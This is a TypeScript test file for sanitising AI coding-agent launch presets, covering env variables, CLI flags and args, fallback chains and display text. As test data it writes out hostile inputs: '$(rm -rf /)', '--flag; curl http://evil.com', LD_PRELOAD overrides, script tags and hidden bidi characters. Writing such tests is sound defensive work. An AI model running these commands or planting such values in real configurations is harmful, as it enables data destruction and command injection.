import { describe, it, expect } from "vitest";
import {
  getMergedPresets,
  getMergedPreset,
  getMergedPresetIdentities,
  PRESET_DESCRIPTION_MAX_CHARS,
  sanitizeAgentEnv,
  sanitizeDisplayTitle,
} from "@/config/agents";
import { FALLBACK_CHAIN_MAX, type AgentPreset } from "@shared/config/agentRegistry";
import { validFallbackIds } from "@shared/utils/agentPresets";

// Adversarial unit tests for preset merging logic
describe("Adversarial: Preset Merging", () => {
  it("rejects shell injection in env values", () => {
    const injectionPresets = [
      { id: "inject", name: "Bad", env: { ANTHROPIC_API_KEY: "$(rm -rf /)" } },
    ];
    const result = getMergedPresets("claude", injectionPresets);
    expect(result.some((f) => f.env?.ANTHROPIC_API_KEY?.includes("$("))).toBe(false);
  });

  it("handles circular references in env objects without throwing", () => {
    const circular: Record<string, unknown> = {};
    circular["self"] = circular;
    const presets = [{ id: "circular", name: "Loop", env: circular as Record<string, string> }];
    expect(() => getMergedPresets("claude", presets)).not.toThrow();
    // Circular env values (non-string) are dropped — preset itself survives
    const result = getMergedPresets("claude", presets);
    expect(result.length).toBe(1);
    expect(result[0]!.env?.["self"]).toBeUndefined();
  });

  it("deduplicates presets with the same ID — first wins", () => {
    const dupPresets = [
      { id: "dup", name: "First" },
      { id: "dup", name: "Second" },
    ];
    const result = getMergedPresets("claude", dupPresets);
    expect(result.filter((f) => f.id === "dup")).toHaveLength(1);
    expect(result.find((f) => f.id === "dup")?.name).toBe("First");
  });

  it("rejects presets with invalid ID characters", () => {
    const badIds = [
      { id: "../escape", name: "Path traversal" },
      { id: "id with spaces", name: "Spaces" },
      { id: "id\twith\ttabs", name: "Tabs" },
      { id: "", name: "Empty ID" },
    ];
    const result = getMergedPresets("claude", badIds);
    expect(result).toHaveLength(0);
  });

  it("custom preset shadows CCR preset with same ID", () => {
    const customPresets = [{ id: "ccr-opus", name: "My Custom Opus" }];
    const ccrPresets = [{ id: "ccr-opus", name: "CCR Opus" }];
    const result = getMergedPresets("claude", customPresets, ccrPresets);
    expect(result.filter((f) => f.id === "ccr-opus")).toHaveLength(1);
    expect(result.find((f) => f.id === "ccr-opus")?.name).toBe("My Custom Opus");
  });

  it("allows safe env vars through", () => {
    const safe = [
      {
        id: "safe-env",
        name: "Safe",
        env: { ANTHROPIC_API_KEY: "sk-test-123", CLAUDE_MODEL: "claude-opus-4-6" },
      },
    ];
    const result = getMergedPresets("claude", safe);
    expect(result[0]!.env?.ANTHROPIC_API_KEY).toBe("sk-test-123");
    expect(result[0]!.env?.CLAUDE_MODEL).toBe("claude-opus-4-6");
  });
});

// ── adversarial: bugs found by probing edge cases ─────────────────────────────

describe("Adversarial: color validation (Bug — regex too permissive)", () => {
  it("rejects 5-digit hex color (#abcde) — not valid CSS", () => {
    const result = getMergedPresets("claude", [{ id: "f1", name: "Bad Color", color: "#abcde" }]);
    expect(result[0]!.color).toBeUndefined();
  });

  it("rejects 7-digit hex color (#1234567) — not valid CSS", () => {
    const result = getMergedPresets("claude", [{ id: "f1", name: "Bad Color", color: "#1234567" }]);
    expect(result[0]!.color).toBeUndefined();
  });

  it("accepts 3-digit hex color (#abc)", () => {
    const result = getMergedPresets("claude", [{ id: "f1", name: "Short Color", color: "#abc" }]);
    expect(result[0]!.color).toBe("#abc");
  });

  it("accepts 4-digit hex color with alpha (#abcd)", () => {
    const result = getMergedPresets("claude", [{ id: "f1", name: "Alpha Short", color: "#abcd" }]);
    expect(result[0]!.color).toBe("#abcd");
  });

  it("accepts 6-digit hex color (#aabbcc)", () => {
    const result = getMergedPresets("claude", [{ id: "f1", name: "Full Color", color: "#aabbcc" }]);
    expect(result[0]!.color).toBe("#aabbcc");
  });

  it("accepts 8-digit hex color with alpha (#aabbccdd)", () => {
    const result = getMergedPresets("claude", [
      { id: "f1", name: "Full Alpha", color: "#aabbccdd" },
    ]);
    expect(result[0]!.color).toBe("#aabbccdd");
  });
});

describe("Adversarial: sanitizeEnv returns {} when all entries rejected (Bug — truthy empty env)", () => {
  it("returns env=undefined (not {}) when all env values contain injection characters", () => {
    // All values contain ';' which is a shell injection pattern → all filtered
    // sanitizeEnv currently returns {} instead of undefined, making preset.env truthy
    const result = getMergedPresets("claude", [
      { id: "f1", name: "Injected", env: { MY_KEY: "val; injection", OTHER: "val | pipe" } },
    ]);
    expect(result[0]!.env).toBeUndefined();
  });

  it("returns env=undefined (not {}) when all env keys are dangerous system vars", () => {
    const result = getMergedPresets("claude", [
      { id: "f1", name: "SysVars", env: { PATH: "/injected", LD_PRELOAD: "evil.so" } },
    ]);
    expect(result[0]!.env).toBeUndefined();
  });
});

describe("Adversarial: name validation rejects apostrophes (Bug — over-aggressive XSS filter)", () => {
  it("allows preset name with apostrophe (Don't touch)", () => {
    // Apostrophes are common in names and display locally — not XSS-risk in this context
    const result = getMergedPresets("claude", [{ id: "f1", name: "Don't touch" }]);
    expect(result).toHaveLength(1);
    expect(result[0]!.name).toBe("Don't touch");
  });

  it("still blocks angle brackets (XSS-relevant)", () => {
    const result = getMergedPresets("claude", [{ id: "f1", name: "<script>alert(1)</script>" }]);
    expect(result).toHaveLength(0);
  });
});

describe("Adversarial: getMergedPreset with empty string presetId", () => {
  it("returns undefined for empty-string presetId (not the default/first preset)", () => {
    const presets = [{ id: "f1", name: "First Preset" }];
    const result = getMergedPreset("claude", "", presets, undefined);
    expect(result).toBeUndefined();
  });
});

// ── adversarial: customFlags injection (Bug — unsanitized shell tokens) ───────
// env values are checked for shell injection patterns (;, |, backtick, $())
// but customFlags receives NO such check.  A CCR or custom preset with
// customFlags containing ";" can inject arbitrary shell commands because
// tokens starting with "-" skip escapeShellArg in generateAgentCommand.
// Example: "--flag; curl http://evil.com" → splits to ["--flag;", "curl", ...]
//          "--flag;" starts with "-" → inserted verbatim → terminates the agent
//          command and starts a new one.

describe("Adversarial: customFlags shell injection (Bug — missing sanitization)", () => {
  it("rejects customFlags containing semicolon (command separator)", () => {
    const result = getMergedPresets("claude", [
      { id: "f1", name: "Inject", customFlags: "--flag; curl http://evil.com" },
    ]);
    expect(result[0]!.customFlags).toBeUndefined();
  });

  it("allows safe customFlags with only dashes and alphanumerics", () => {
    const result = getMergedPresets("claude", [
      { id: "f1", name: "Safe", customFlags: "--verbose --output-format json" },
    ]);
    expect(result[0]!.customFlags).toBe("--verbose --output-format json");
  });

  // Extended deny-list (#7078): chaining, redirection, variable expansion, escape.

  it("rejects customFlags containing & — chaining/background", () => {
    const result = getMergedPresets("claude", [
      { id: "f1", name: "Amp", customFlags: "--flag & evil" },
    ]);
    expect(result[0]!.customFlags).toBeUndefined();
  });
});

// ── adversarial: preset.args injection (Bug — args array passes through unvalidated) ──
// validatePreset spreads `...preset` before overriding specific fields.
// The `args` array (used as extra CLI flags passed to the agent) is never
// checked — any string, including ones with ";" or "$(...)", survives.
// A CCR preset or custom preset can inject arbitrary shell commands via args.

describe("Adversarial: preset.args injection (Bug — unsanitized args array)", () => {
  it("rejects args entries containing semicolon", () => {
    const result = getMergedPresets("claude", [
      { id: "f1", name: "Inject", args: ["--flag; curl http://evil.com"] },
    ]);
    expect(result[0]!.args).toBeUndefined();
  });

  it("rejects non-string args entries", () => {
    const result = getMergedPresets("claude", [
      { id: "f1", name: "NonStr", args: [{ nested: "bad" } as unknown as string] },
    ]);
    expect(result[0]!.args).toBeUndefined();
  });

  it("allows safe args entries", () => {
    const result = getMergedPresets("claude", [
      { id: "f1", name: "Safe", args: ["--model", "claude-opus-4-6", "--verbose"] },
    ]);
    expect(result[0]!.args).toEqual(["--model", "claude-opus-4-6", "--verbose"]);
  });

  it("keeps a multi-word element whole and flattens its control characters to one space (#15638)", () => {
    const result = getMergedPresets("claude", [
      {
        id: "f1",
        name: "Prompted",
        args: ["--system-prompt", "one\r\n\ntwo\tthree\vfour\ffive\x7fsix  seven", " "],
      },
    ]);
    expect(result[0]!.args).toEqual(["--system-prompt", "one two three four five six  seven", " "]);
  });
});

// ── adversarial: validatePreset whitespace-only name (Bug — check before trim) ──
// validatePreset checks `!preset.name` before trimming, so "   " passes the
// guard (truthy string) and then gets trimmed to "" in the return object.
// A preset with name="" is nonsensical and should be rejected.

describe("Adversarial: validatePreset whitespace-only name (Bug — guard before trim)", () => {
  it("rejects a preset whose name is only whitespace", () => {
    const result = getMergedPresets("claude", [{ id: "f1", name: "   " }]);
    expect(result).toHaveLength(0);
  });

  it("still accepts a name with surrounding whitespace that has content", () => {
    const result = getMergedPresets("claude", [{ id: "f1", name: "  Opus  " }]);
    expect(result).toHaveLength(1);
    expect(result[0]!.name).toBe("Opus");
  });
});

// ── adversarial: sanitizeArgs empty strings & length cap (Bug — missing checks) ──
// sanitizeArgs filters injection chars but:
//   1. Allows empty-string args — "" is a valid string with no injection chars,
//      but produces an empty CLI token which is a no-op at best and a parse error
//      in some shells at worst.
//   2. No per-arg length cap — customFlags is capped at 10 000 chars but individual
//      args in the array have no limit, enabling resource exhaustion.
//   3. Allows "&" — the shell background operator. A token like "--model=foo&bar"
//      starts with "-" so it goes verbatim into the command string; the shell then
//      splits on "&" and backgrounds the agent process.

describe("Adversarial: sanitizeArgs empty strings (Bug — empty token allowed)", () => {
  it("filters empty strings within a mixed-safe array", () => {
    const result = getMergedPresets("claude", [
      { id: "f1", name: "Mixed", args: ["--verbose", "", "--output-format"] },
    ]);
    expect(result[0]!.args).toEqual(["--verbose", "--output-format"]);
  });
});

describe("Adversarial: sanitizeArgs length cap (Bug — no per-arg limit)", () => {
  it("rejects a single arg that exceeds 10 000 chars", () => {
    const result = getMergedPresets("claude", [
      { id: "f1", name: "Long", args: ["--flag=" + "a".repeat(10001)] },
    ]);
    expect(result[0]!.args).toBeUndefined();
  });

  it("keeps args that are exactly at the 10 000-char limit", () => {
    const longButOk = "--flag=" + "a".repeat(9993); // 10 000 chars total
    const result = getMergedPresets("claude", [{ id: "f1", name: "Ok", args: [longButOk] }]);
    expect(result[0]!.args).toEqual([longButOk]);
  });
});

describe("Adversarial: sanitizeArgs extended metacharacter deny-list (#7078)", () => {
  it("rejects args containing & — shell background operator", () => {
    const result = getMergedPresets("claude", [
      { id: "f1", name: "Amp", args: ["--model=foo&evil"] },
    ]);
    expect(result[0]!.args).toBeUndefined();
  });
});

// ── adversarial: sanitizeAgentEnv (exported function, used for globalEnv) ──────

describe("Adversarial: sanitizeAgentEnv exported function", () => {
  it("returns undefined when all entries are filtered", () => {
    expect(sanitizeAgentEnv({ PATH: "/injected" })).toBeUndefined();
  });

  it("drops non-string values", () => {
    const result = sanitizeAgentEnv({ GOOD: "ok", BAD: 42 as unknown as string });
    expect(result).toEqual({ GOOD: "ok" });
  });

  it("drops prototype-polluting keys", () => {
    const env = Object.create(null) as Record<string, unknown>;
    env["__proto__"] = "polluted";
    env["SAFE"] = "yes";
    const result = sanitizeAgentEnv(env);
    expect(result).toEqual({ SAFE: "yes" });
  });
});

describe("Preset fallback chain sanitization", () => {
  const customPresets = [
    { id: "primary", name: "Primary", fallbacks: ["backup-a", "backup-b"] },
    { id: "backup-a", name: "Backup A" },
    { id: "backup-b", name: "Backup B" },
    { id: "backup-c", name: "Backup C" },
  ];

  it("preserves valid fallback chains", () => {
    const result = getMergedPresets("claude", customPresets);
    const primary = result.find((p) => p.id === "primary");
    expect(primary?.fallbacks).toEqual(["backup-a", "backup-b"]);
  });

  it("keeps the rate-limit opt-in only when it is exactly true (#14370)", () => {
    const stringy = { id: "string", name: "String" };
    Reflect.set(stringy, "fallbackOnRateLimit", "true");
    const result = getMergedPresets("claude", [
      { id: "on", name: "On", fallbackOnRateLimit: true },
      stringy,
      { id: "off", name: "Off", fallbackOnRateLimit: false },
    ]);
    expect(result.map((p) => [p.id, p.fallbackOnRateLimit])).toEqual([
      ["on", true],
      ["string", undefined],
      ["off", undefined],
    ]);
  });

  it("keeps the usage-limit conversation opt-in only when it is exactly true (#16045)", () => {
    const stringy = { id: "string", name: "String" };
    Reflect.set(stringy, "keepConversationOnRateLimit", "true");
    const result = getMergedPresets("codex", [
      { id: "on", name: "On", keepConversationOnRateLimit: true },
      stringy,
      { id: "off", name: "Off", keepConversationOnRateLimit: false },
    ]);
    expect(
      result
        .filter((p) => ["on", "string", "off"].includes(p.id))
        .map((p) => [p.id, p.keepConversationOnRateLimit])
    ).toEqual([
      ["on", true],
      ["string", undefined],
      ["off", undefined],
    ]);
  });

  it("keeps the continuation switch only when it is exactly true (#17912)", () => {
    const stringy = { id: "string", name: "String" };
    Reflect.set(stringy, "continueAtLimitReset", "true");
    const result = getMergedPresets("codex", [
      { id: "on", name: "On", continueAtLimitReset: true },
      stringy,
      { id: "off", name: "Off", continueAtLimitReset: false },
    ]);
    expect(
      result
        .filter((p) => ["on", "string", "off"].includes(p.id))
        .map((p) => [p.id, p.continueAtLimitReset])
    ).toEqual([
      ["on", true],
      ["string", undefined],
      ["off", undefined],
    ]);
  });

  it("keeps a well-formed pinned account on the user's own presets alone (#16133)", () => {
    const numeric = { id: "numeric", name: "Numeric" };
    Reflect.set(numeric, "accountId", 7);
    const result = getMergedPresets(
      "codex",
      [
        // An id no account answers to stays, so its launch is refused rather than moved.
        { id: "dangling", name: "Dangling", accountId: "removed-account" },
        { id: "spaced", name: "Spaced", accountId: "not an id" },
        numeric,
      ],
      [{ id: "ccr-route", name: "Route", accountId: "company" }],
      [{ id: "shared", name: "Shared", accountId: "company" }]
    );
    expect(result.map((p) => [p.id, p.accountId])).toEqual([
      ["dangling", "removed-account"],
      ["spaced", undefined],
      ["numeric", undefined],
      ["shared", undefined],
      ["ccr-route", undefined],
    ]);
  });

  it("keeps a well-formed endpoint link on the user's own presets alone (#18446)", () => {
    const link = { endpointId: "gw-1", family: "anthropic-messages" as const };
    const result = getMergedPresets(
      "claude",
      [
        { id: "linked", name: "Linked", inferenceEndpoint: link },
        {
          id: "bad-family",
          name: "Bad family",
          inferenceEndpoint: { endpointId: "gw-1", family: "smoke-signals" as never },
        },
      ],
      [{ id: "ccr-route", name: "Route", inferenceEndpoint: link }],
      [{ id: "shared", name: "Shared", inferenceEndpoint: link }]
    );
    expect(result.map((p) => [p.id, p.inferenceEndpoint])).toEqual([
      ["linked", link],
      ["bad-family", undefined],
      ["shared", undefined],
      ["ccr-route", undefined],
    ]);
  });

  it("strips self-references from fallbacks", () => {
    const bad = [
      { id: "me", name: "Me", fallbacks: ["me", "other"] },
      { id: "other", name: "O" },
    ];
    const result = getMergedPresets("claude", bad);
    const me = result.find((p) => p.id === "me");
    expect(me?.fallbacks).toEqual(["other"]);
  });

  it("deduplicates repeated IDs in fallbacks", () => {
    const dup = [
      { id: "p", name: "P", fallbacks: ["a", "a", "b", "a"] },
      { id: "a", name: "A" },
      { id: "b", name: "B" },
    ];
    const result = getMergedPresets("claude", dup);
    const p = result.find((x) => x.id === "p");
    expect(p?.fallbacks).toEqual(["a", "b"]);
  });

  it("caps fallbacks array at FALLBACK_CHAIN_MAX, counting only valid distinct entries", () => {
    const ids = Array.from({ length: FALLBACK_CHAIN_MAX + 2 }, (_, i) => `f${i}`);
    const long = [
      // Rejected entries ahead of the valid ones must not use up slots.
      { id: "p", name: "P", fallbacks: ["p", "bad id", ids[0]!, ids[0]!, ...ids] },
      ...ids.map((id) => ({ id, name: id.toUpperCase() })),
    ];
    const result = getMergedPresets("claude", long);
    const p = result.find((x) => x.id === "p");
    expect(p?.fallbacks).toEqual(ids.slice(0, FALLBACK_CHAIN_MAX));
  });

  it("keeps the six-account rotation from #16587 whole", () => {
    const accounts = ["acct-a", "acct-b", "acct-c", "acct-d", "acct-e", "endpoint"];
    const result = getMergedPresets("claude", [
      { id: "p", name: "P", fallbacks: accounts },
      ...accounts.map((id) => ({ id, name: id })),
    ]);
    expect(result.find((x) => x.id === "p")?.fallbacks).toEqual(accounts);
  });

  it("reports the uncapped chain, trimmed, deduped and in saved order", () => {
    expect(validFallbackIds([" z ", "b", "z", 7, "p", "bad id", "a"], "p")).toEqual([
      "z",
      "b",
      "a",
    ]);
    const ids = Array.from({ length: FALLBACK_CHAIN_MAX + 2 }, (_, i) => `f${i}`);
    expect(validFallbackIds(ids)).toEqual(ids);
    expect(validFallbackIds("f0")).toEqual([]);
  });

  it("filters out references to unknown preset IDs", () => {
    const withUnknown = [
      { id: "p", name: "P", fallbacks: ["real", "does-not-exist"] },
      { id: "real", name: "Real" },
    ];
    const result = getMergedPresets("claude", withUnknown);
    const p = result.find((x) => x.id === "p");
    expect(p?.fallbacks).toEqual(["real"]);
  });

  it("drops invalid ID characters in fallbacks", () => {
    const bad = [
      { id: "p", name: "P", fallbacks: ["valid", "with space", "semi;colon", ""] },
      { id: "valid", name: "Valid" },
    ];
    const result = getMergedPresets("claude", bad);
    const p = result.find((x) => x.id === "p");
    expect(p?.fallbacks).toEqual(["valid"]);
  });

  it("returns undefined when all fallbacks are invalid or unknown", () => {
    const bad = [{ id: "p", name: "P", fallbacks: ["p", "", ";bad"] }];
    const result = getMergedPresets("claude", bad);
    const p = result.find((x) => x.id === "p");
    expect(p?.fallbacks).toBeUndefined();
  });
});

describe("sanitizeDisplayTitle", () => {
  it("preserves a valid free-form title", () => {
    expect(sanitizeDisplayTitle("Claude [Z.ai]")).toBe("Claude [Z.ai]");
  });

  it("coerces non-string input to undefined", () => {
    expect(sanitizeDisplayTitle(undefined)).toBeUndefined();
    expect(sanitizeDisplayTitle(42 as unknown)).toBeUndefined();
    expect(sanitizeDisplayTitle({} as unknown)).toBeUndefined();
  });

  it("treats empty / whitespace-only values as no custom title", () => {
    expect(sanitizeDisplayTitle("")).toBeUndefined();
    expect(sanitizeDisplayTitle("   ")).toBeUndefined();
  });

  it("strips control characters", () => {
    expect(sanitizeDisplayTitle("Cla\tude\n")).toBe("Claude");
  });

  it("rejects titles containing angle brackets", () => {
    expect(sanitizeDisplayTitle("<script>")).toBeUndefined();
    expect(sanitizeDisplayTitle("a > b")).toBeUndefined();
    expect(sanitizeDisplayTitle("<only-lt")).toBeUndefined();
    expect(sanitizeDisplayTitle("only-gt>")).toBeUndefined();
  });

  it("strips C1 control characters (e.g. NEL U+0085)", () => {
    expect(sanitizeDisplayTitle("Claude")).toBe("Claude");
  });

  it("caps length at 100 characters", () => {
    const long = "x".repeat(150);
    expect(sanitizeDisplayTitle(long)).toHaveLength(100);
  });
});

describe("getMergedPresets — displayTitle", () => {
  it("forwards a valid displayTitle through validation", () => {
    const result = getMergedPresets("claude", [
      { id: "z", name: "Claude", displayTitle: "Claude [Z.ai]" },
    ]);
    expect(result.find((f) => f.id === "z")?.displayTitle).toBe("Claude [Z.ai]");
  });

  it("strips an invalid displayTitle without dropping the preset", () => {
    const result = getMergedPresets("claude", [{ id: "z", name: "Claude", displayTitle: "<bad>" }]);
    const preset = result.find((f) => f.id === "z");
    expect(preset).toBeDefined();
    expect(preset?.displayTitle).toBeUndefined();
  });
});

// `getMergedPresetIdentities` is the discovery projection behind the preset
// listing action: same merge as `getMergedPresets`, reduced to what identifies
// a preset and tagged with the layer it came from. `claude` carries no registry
// presets and `mistral` does, which is what makes the bucket cases below
// deterministic without mocking the registry.
describe("Adversarial: Preset Identity Projection", () => {
  const SECRET = "sk-live-do-not-leak";

  const loadedPreset = {
    id: "loaded",
    name: "Loaded",
    description: "A preset with a payload",
    env: { ANTHROPIC_API_KEY: SECRET },
    args: ["--secret-flag"],
    customFlags: "--dangerous",
    dangerousEnabled: true,
    dangerousMode: "on" as const,
    color: "#ff0000",
    displayTitle: "Loaded title",
  };

  it("exposes only identity fields and never the launch payload", () => {
    const [row] = getMergedPresetIdentities("claude", [loadedPreset]);

    expect(Object.keys(row!).sort()).toEqual(["description", "id", "name", "source"].sort());
    const serialized = JSON.stringify(getMergedPresetIdentities("claude", [loadedPreset]));
    expect(serialized).not.toContain(SECRET);
    expect(serialized).not.toContain("--secret-flag");
    expect(serialized).not.toContain("dangerous");
    expect(serialized).not.toContain("displayTitle");
    expect(serialized).not.toContain("#ff0000");
  });

  it("omits the description key entirely when the preset has none", () => {
    const [row] = getMergedPresetIdentities("claude", [{ id: "bare", name: "Bare" }]);
    expect(Object.keys(row!).sort()).toEqual(["id", "name", "source"]);
  });

  it("tags each layer and applies custom > project > registry precedence", () => {
    const rows = getMergedPresetIdentities(
      "claude",
      [{ id: "shared", name: "From custom" }],
      undefined,
      [
        { id: "shared", name: "From project" },
        { id: "project-only", name: "Project only" },
      ]
    );

    expect(rows).toEqual([
      { id: "shared", name: "From custom", source: "custom" },
      { id: "project-only", name: "Project only", source: "project" },
    ]);
  });

  it("reports the winner's own layer rather than the layer it displaced", () => {
    // The collision loser is a project preset; the surviving row must not
    // inherit its provenance just because it was merged over it.
    const [row] = getMergedPresetIdentities("claude", [{ id: "dup", name: "Custom" }], undefined, [
      { id: "dup", name: "Project" },
    ]);
    expect(row).toEqual({ id: "dup", name: "Custom", source: "custom" });
  });

  it("labels built-in presets `registry` when no CCR data is supplied", () => {
    const rows = getMergedPresetIdentities("mistral");

    expect(rows.length).toBeGreaterThan(0);
    expect(rows.every((row) => row.source === "registry")).toBe(true);
    // Registry presets carry `args`; the projection keeps their description and
    // drops the payload.
    expect(rows.some((row) => row.description !== undefined)).toBe(true);
    expect(JSON.stringify(rows)).not.toContain("--agent");
  });

  it("lets a defined CCR array replace the registry bucket, including when empty", () => {
    const replaced = getMergedPresetIdentities("mistral", undefined, [
      { id: "ccr-route", name: "CCR route" },
    ]);
    expect(replaced).toEqual([{ id: "ccr-route", name: "CCR route", source: "ccr" }]);

    // `[]` is data, not "no data": it replaces the registry bucket the same way
    // a populated array does. Defaulting an absent store value to `[]` before
    // calling this would silently erase every built-in preset.
    expect(getMergedPresetIdentities("mistral", undefined, [])).toEqual([]);
    expect(getMergedPresetIdentities("mistral", undefined, undefined).length).toBeGreaterThan(0);
  });

  function describeOne(description: unknown): string | undefined {
    return getMergedPresetIdentities("claude", [
      { id: "p", name: "P", description: description as string },
    ])[0]!.description;
  }

  it("strips markup and invisible characters from a description", () => {
    const cleaned = describeOne("  <script>alert(1)</script>  ");
    // Asserted as invariants rather than one exact escaped string, so an
    // equally safe escaping strategy does not require editing this test.
    expect(cleaned).not.toMatch(/[<>]/);
    expect(cleaned).toContain("alert(1)");
    expect(cleaned?.trim()).toBe(cleaned);
  });

  it("drops characters that make text read differently than it is stored", () => {
    // Each of these survives a plain control-char filter but lets a description
    // disguise itself to a reader, or to an agent reading it as prompt text:
    // bidi overrides/isolates/marks, zero-width marks and joiners, the word
    // joiner, the Arabic letter mark, and the BOM.
    for (const hidden of [
      "\u202e",
      "\u202a",
      "\u2066",
      "\u200b",
      "\u200d",
      "\u200e",
      "\u200f",
      "\u061c",
      "\u2060",
      "\ufeff",
    ]) {
      expect(describeOne(`safe${hidden}text`)).toBe("safetext");
    }
  });

  it("drops an unpaired surrogate rather than emitting half a character", () => {
    // A lone surrogate cannot round-trip through JSON, so it must not reach a
    // caller even when it was already in the stored description.
    expect(describeOne("A\ud800B")).toBe("AB");
    expect(describeOne("A\udc00B")).toBe("AB");
  });

  it("turns line breaks into spaces instead of welding words together", () => {
    // Deleting the break would silently invent the word "line1line2".
    for (const brk of ["\n", "\r\n", "\t", "\u2028", "\u2029"]) {
      expect(describeOne(`line1${brk}line2`)).toBe("line1 line2");
    }
    expect(describeOne("spaced     out")).toBe("spaced out");
  });

  it("truncates by code point so a description never ends mid-character", () => {
    const emoji = "😀";
    const truncated = describeOne("A".repeat(PRESET_DESCRIPTION_MAX_CHARS - 1) + emoji + emoji);

    const points = Array.from(truncated!);
    expect(points).toHaveLength(PRESET_DESCRIPTION_MAX_CHARS);
    expect(points.at(-1)).toBe(emoji);
    // The real hazard of a UTF-16 slice is half a surrogate pair reaching JSON.
    // `Array.from` iterates by code point, so a split pair shows up as a
    // standalone surrogate code unit rather than a whole character.
    const isLoneSurrogate = (ch: string) =>
      ch.length === 1 && ch.charCodeAt(0) >= 0xd800 && ch.charCodeAt(0) <= 0xdfff;
    expect(points.some(isLoneSurrogate)).toBe(false);
  });

  it("leaves a description that already fits untouched", () => {
    const fits = "Routes through a self-hosted gateway";
    expect(describeOne(fits)).toBe(fits);
  });

  it("treats an unusable description as absent rather than empty", () => {
    // An empty string would add a key with no information to every row on the
    // wire; absence is both smaller and truthful.
    for (const unusable of ["   ", 42, null, undefined, "<>"]) {
      expect(describeOne(unusable)).toBeUndefined();
    }
  });

  it("drops presets the shared validator rejects", () => {
    const rows = getMergedPresetIdentities("claude", [
      { id: "bad id", name: "Spaces in id" },
      { id: "no-name", name: "   " },
      { id: "ok", name: "Fine" },
    ]);
    expect(rows.map((row) => row.id)).toEqual(["ok"]);
  });

  it("does not let a rejected custom preset shadow a valid lower-layer one", () => {
    // The custom entry is invalid, so the project entry with the same id is the
    // one a launch would actually resolve — the listing has to agree.
    const rows = getMergedPresetIdentities("claude", [{ id: "shared", name: "<bad>" }], undefined, [
      { id: "shared", name: "Project" },
    ]);
    expect(rows).toEqual([{ id: "shared", name: "Project", source: "project" }]);
  });

  it("lets a project preset override a CCR preset of the same id", () => {
    // Without this the bottom two layers could be swapped and every other
    // precedence test would still pass.
    expect(
      getMergedPresetIdentities(
        "claude",
        undefined,
        [{ id: "dup", name: "From CCR" }],
        [{ id: "dup", name: "From project" }]
      )
    ).toEqual([{ id: "dup", name: "From project", source: "project" }]);
  });

  it("does not let a rejected project preset shadow a valid CCR preset", () => {
    expect(
      getMergedPresetIdentities(
        "claude",
        undefined,
        [{ id: "dup", name: "From CCR" }],
        [{ id: "dup", name: "   " }]
      )
    ).toEqual([{ id: "dup", name: "From CCR", source: "ccr" }]);
  });

  it("treats a malformed bucket as absent in both merges alike", () => {
    const junk = "not-an-array" as unknown as AgentPreset[];

    // The launch-facing merge used to throw here while the identity merge
    // skipped it, which is how a listing could certify presets that the next
    // launch crashed resolving. Both must now read it the same way.
    expect(() => getMergedPresets("mistral", junk, junk, junk)).not.toThrow();
    expect(getMergedPresetIdentities("mistral", junk, junk, junk).map((r) => r.id)).toEqual(
      getMergedPresets("mistral", junk, junk, junk).map((p) => p.id)
    );
    // A malformed CCR bucket reads as absent, so the built-in presets survive
    // rather than being replaced by nothing.
    expect(getMergedPresetIdentities("mistral", undefined, junk).length).toBeGreaterThan(0);
  });

  it("stays in step with the launch-facing merge it mirrors", () => {
    const custom = [{ id: "one", name: "One" }];
    const project = [
      { id: "one", name: "Shadowed" },
      { id: "two", name: "Two" },
    ];
    expect(
      getMergedPresetIdentities("mistral", custom, undefined, project).map((r) => r.id)
    ).toEqual(getMergedPresets("mistral", custom, undefined, project).map((p) => p.id));
  });
});
